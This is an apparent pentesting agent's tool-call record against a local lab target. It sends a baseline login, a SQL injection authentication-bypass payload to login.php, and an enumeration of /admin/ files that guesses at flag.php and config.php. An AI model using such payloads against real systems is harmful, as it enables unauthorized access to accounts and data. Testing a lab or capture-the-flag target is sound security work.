# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_baseline","params":{"body":"username=testuser\u0026password=testpass123","content-type":"application/x-www-form-urlencoded","max-body-size":4000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"错误凭据基线响应","tool_name":"do_http_request"},{"identifier":"login_sqli_bypass","params":{"body":"username=admin'-- -\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":4000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"LOGIN SQL 注入认证绕过测试","tool_name":"do_http_request"},{"identifier":"admin_file_enum","params":{"concurrent":8,"fuzztag":true,"max-body-size":1500,"max-requests":8,"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/{{params(f)}}","variables":{"f":["index.php","login.php","panel.php","dashboard.php","flag.php","config.php","upload.php","users.php"]}},"reason":"枚举 /admin/ 目录下文件","tool_name":"do_http_request"}],"identifier":"login_sqli_baseline_and_admin_files"}
```

